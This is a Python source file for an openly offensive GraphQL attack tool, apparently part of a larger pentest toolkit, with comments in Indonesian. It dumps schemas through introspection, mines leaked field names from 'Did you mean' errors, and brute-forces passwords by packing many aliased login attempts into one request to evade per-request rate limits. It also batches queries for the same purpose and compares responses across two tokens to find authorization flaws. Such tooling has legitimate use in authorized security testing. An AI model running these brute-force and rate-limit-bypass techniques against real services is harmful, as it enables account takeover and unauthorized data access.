#!/usr/bin/env python3
"""offensive-graphql - schema extraction and abuse.

Introspection dump, field-suggestion mining when introspection is disabled,
alias-based brute inside one request, query batching for rate-limit bypass,
and a two-token object authorization probe.
"""
import argparse
import json
import os
import re
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

INTROSPECT = """
query IntrospectionQuery {
  __schema {
    queryType { name }
    mutationType { name }
    types { kind name fields { name args { name type { name kind ofType { name } } } type { name kind ofType { name } } } }
  }
}
"""


def gql(url, query, token=None, timeout=20, batch=None):
    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    payload = batch if batch is not None else {"query": query}
    r = net.post(url, data=json.dumps(payload), headers=headers, timeout=timeout)
    try:
        return json.loads(r.text), r
    except Exception:
        return None, r


def dump_schema(url, token, timeout, out):
    log.info("introspection")
    data, r = gql(url, INTROSPECT, token, timeout)
    if not data or "errors" in data:
        log.warn(f"introspection ditolak (status {r.status})")
        return None
    types = data["data"]["__schema"]["types"]
    rows = []
    for t in types:
        if t["kind"] != "OBJECT" or not t.get("fields") or t["name"].startswith("__"):
            continue
        for f in t["fields"]:
            args = ",".join(a["name"] for a in f.get("args") or [])
            rows.append((t["name"], f["name"], args))
    log.table(rows[:200], ["type", "field", "args"])
    log.ok(f"{len(rows)} field dari {len({r[0] for r in rows})} type")
    if out:
        log.save(os.path.dirname(out) or ".", os.path.basename(out),
                 json.dumps(data, indent=2))
        log.ok(f"schema -> {out}")
    return data


def suggest(url, token, timeout):
    """Introspection mati? error 'Did you mean' membocorkan field."""
    log.info("field suggestion mining")
    probe = "{__schema{}}"
    data, r = gql(url, probe, token, timeout)
    text = r.text
    hits = set(re.findall(r'Did you mean ["\']?([A-Za-z0-9_]+)', text))
    if hits:
        log.ok("field bocor: " + ", ".join(sorted(hits)))
        return hits
    log.warn("tidak ada saran field")
    return set()


def alias_brute(url, token, field, values, timeout):
    """N percobaan dalam satu request (alias), membypass rate limit per-request."""
    log.info(f"alias brute {field}: {len(values)} nilai dalam 1 request")
    parts = []
    for i, v in enumerate(values):
        parts.append(f'a{i}:{field}(password:"{v}"){{ __typename }}')
    q = "{" + " ".join(parts) + "}"
    data, r = gql(url, q, token, timeout)
    log.info(f"status {r.status} len {r.length}")
    if data and data.get("data"):
        for k in data["data"]:
            if data["data"][k]:
                log.ok(f"alias {k} mengembalikan data: {data['data'][k]}")
    return data


def batch_probe(url, token, query, n, timeout):
    log.info(f"batching {n} query dalam 1 array")
    arr = [{"query": query} for _ in range(n)]
    data, r = gql(url, query, token, timeout, batch=arr)
    log.info(f"status {r.status} len {r.length}")
    if isinstance(data, list):
        log.ok(f"batch diterima: {len(data)} respons")
    return data


def run(a):
    log.banner("graphql")
    if not a.url:
        log.err("butuh --url https://t/graphql")
        return 1

    if a.schema:
        dump_schema(a.url, a.token, a.timeout, a.out)
    if a.suggest:
        suggest(a.url, a.token, a.timeout)
    if a.alias:
        values = a.alias.split(",")
        alias_brute(a.url, a.token, a.field, values, a.timeout)
    if a.batch:
        batch_probe(a.url, a.token, a.query or "{__typename}", a.batch, a.timeout)
    if a.query:
        data, r = gql(a.url, a.query, a.token, a.timeout)
        print(json.dumps(data, indent=2)[:4000] if data else r.text[:2000])
    if a.two_token and a.token2:
        log.info("uji otorisasi objek (dua token)")
        q = a.query or "{ me { id email } }"
        for label, tok in (("A", a.token), ("B", a.token2)):
            d, r = gql(a.url, q, tok, a.timeout)
            log.ok(f"token {label}: status {r.status} len {r.length} "
                   f"data={json.dumps(d)[:120] if d else '-'}")
    if a.evidence:
        log.evidence(a.evidence, "graphql.jsonl", {"url": a.url})
    return 0


def add_args(p):
    p.add_argument("--url", default="")
    p.add_argument("--token", default="")
    p.add_argument("--token2", default="")
    p.add_argument("--schema", action="store_true")
    p.add_argument("--suggest", action="store_true")
    p.add_argument("--alias", default="", help="password1,password2,...")
    p.add_argument("--field", default="login")
    p.add_argument("--batch", type=int, default=0)
    p.add_argument("--query", default="")
    p.add_argument("--two-token", action="store_true")
    p.add_argument("--out", default="")
    p.add_argument("--timeout", type=float, default=20)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_graphql", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
